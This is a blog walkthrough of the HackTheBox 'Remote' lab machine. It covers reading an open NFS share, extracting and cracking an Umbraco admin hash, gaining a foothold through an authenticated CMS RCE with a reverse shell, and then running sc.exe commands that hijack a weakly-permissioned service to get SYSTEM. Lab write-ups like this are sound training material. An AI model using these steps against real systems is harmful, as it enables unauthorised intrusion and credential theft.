---
title: "Hackthebox Remote Walkthrough"
description: "Hackthebox Remote Walkthrough"
date: 2026-11-26 13:11:37 +0530
categories: [Walkthrough]
tags: [hackthebox,Remote,Walkthrough,Windows]
image :
    path : /assets/img/remote/banner.png
---

- Remote is a Windows Easy Level Machine . an open NFS export leaks the Umbraco CMS database , i crack the admin hash out of it , use an authenticated Umbraco RCE for a foothold , and then abuse a weak-permissioned Windows service for SYSTEM .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap .

```
$ nmap -sC -sV -p- 10.129.230.172 --min-rate=5000 -oN remote.nmap

21/tcp    open  ftp           Microsoft ftpd (anonymous allowed)
80/tcp    open  http          Microsoft HTTPAPI httpd 2.0
|_http-title: Home - Acme Widgets
111/tcp   open  rpcbind
2049/tcp  open  mountd / nfs
135,139,445  rpc / netbios / smb
5985/tcp  open  winrm
```

- anonymous FTP is empty , the website is an "Acme Widgets" page , and crucially there's NFS on 2049 . let's see what's exported .

![](/assets/img/remote/20251220000612.png)

```
$ showmount -e 10.129.230.172
Export list for 10.129.230.172:
/site_backups (everyone)
```

- `/site_backups` is readable by everyone . i mount it and start digging .

```
$ sudo mount -t nfs -o nolock 10.129.230.172:/site_backups /mnt/nfs
```

- grepping around tells me this is an Umbraco `7.12.4` site . Umbraco stores its data in `App_Data\Umbraco.sdf` , and running `strings` on that file dumps the user table including the admin password hash .

```
$ strings /mnt/nfs/App_Data/Umbraco.sdf
adminadmin@htb.localb8be16afba8c314ad33d812f22a04991b90e2aaa{"hashAlgorithm":"SHA1"}
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- the hash `b8be16afba8c314ad33d812f22a04991b90e2aaa` is a plain SHA1 . it cracks instantly .

![](/assets/img/remote/20251220003722.png)

```
admin baconandcheese
```

- i log into the Umbraco backoffice with `admin@htb.local : baconandcheese` . Umbraco `7.12.4` has a known authenticated RCE that abuses the xslt / razor template feature to run commands as the web user .

![](/assets/img/remote/20251220011809.png)
![](/assets/img/remote/20251220011320.png)
![](/assets/img/remote/20251220011544.png)
![](/assets/img/remote/20251220011751.png)

- i feed it a PowerShell reverse shell and catch a session as the IIS app-pool user , which can read the user flag .

![](/assets/img/remote/20251220012253.png)
![](/assets/img/remote/20251220012312.png)

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- enumerating services , the `UsoSvc` service is misconfigured : my low-priv user can reconfigure it . that means i can point its binary path at my own command and restart it , and the service runs as SYSTEM .

![](/assets/img/remote/20251220013441.png)
![](/assets/img/remote/20251220013547.png)

```
sc.exe config UsoSvc binPath="C:\Users\Public\rev.exe"
sc.exe stop UsoSvc
sc.exe start UsoSvc
```

- the service kicks off my payload as SYSTEM and i get a privileged shell .

![](/assets/img/remote/20251220013639.png)

```
C:\Windows\system32> whoami
nt authority\system
C:\Users\Administrator\Desktop> type root.txt
```

- Remote done . an exposed NFS share handed me the CMS database , the admin hash was trivially crackable , Umbraco gave the foothold , and a service with weak permissions was the classic Windows privesc .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
